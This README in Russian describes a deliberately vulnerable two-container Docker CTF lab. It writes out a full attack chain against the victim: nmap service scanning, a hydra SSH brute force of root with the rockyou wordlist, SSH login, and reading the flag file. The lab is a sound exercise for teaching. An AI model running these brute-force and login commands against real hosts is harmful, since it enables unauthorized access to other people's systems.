# Vulnerable Stand: `stand3` + attacker

Небольшой CTF-стенд из двух контейнеров:

- `stand3`: контейнер-жертва с простым hello-world сайтом магазина и SSH
- `attacker`: контейнер для разведки и атаки с `host`, `nmap`, `hydra`

Внутри контейнера `stand3` лежит файл `/root/flag.txt`.

## Состав проекта

- `docker-compose.yml` - запуск двух сервисов
- `stand3/Dockerfile` - образ жертвы с `nginx`, `sshd` и флагом
- `stand3/start.sh` - запуск `nginx` и `sshd`
- `attacker/Dockerfile` - образ атакующего контейнера
- `attacker/bash_history` - предзаполненная история команд
- `rockyou.txt` - словарь, который копируется в `/rockyou.txt`
- `web/index.html` - статический сайт

## Запуск

Требования:

- Docker
- Docker Compose Plugin

Сборка и запуск:

```bash
docker compose up --build -d
```

Проверка:

```bash
docker compose ps
```

Остановка:

```bash
docker compose down
```

## Доступные сервисы

На хосте контейнер `stand3` поднимает:

- HTTP на `80/tcp`
- SSH на `22/tcp`

Если эти порты уже заняты на вашей машине, измените привязки портов в `docker-compose.yml`.

Внутри сети Docker контейнер `attacker` видит цель по имени `stand3`.

## Контейнер attacker

В контейнере `attacker` уже установлены:

- `host`
- `nmap`
- `hydra`

Также в корне лежит словарь:

```bash
/rockyou.txt
```

Файл доступен на чтение всем пользователям.

История `bash` внутри контейнера уже содержит команды:

```bash
host stand3
nmap --top-ports 100 -sV stand3
hydra -l root -P /rockyou.txt stand3 ssh -s 22
ssh stand3
```

Для быстрого входа в контейнер `attacker` можно использовать скрипт:

```bash
./start_task
```

## Задание

1. Зайти в контейнер `attacker`.
2. Определить IP или DNS-имя цели.
3. Просканировать `stand3` с помощью `nmap`.
4. Найти доступные сервисы.
5. Подобрать пароль к `root` через `hydra` и словарь `/rockyou.txt`.
6. Подключиться по SSH к `stand3`.
7. Получить содержимое `/root/flag.txt`.

Вход в атакующий контейнер:

```bash
docker compose exec attacker bash
```

Пример разведки и атаки:

```bash
host stand3
nmap --top-ports 100 -sV stand3
hydra -l root -P /rockyou.txt stand3 ssh -s 22
```

После нахождения пароля подключение:

```bash
ssh root@stand3
```

После входа прочитайте:

```bash
cat /root/flag.txt
```

## Примечание

Стенд намеренно небезопасен и предназначен только для локальных лабораторных работ и CTF.
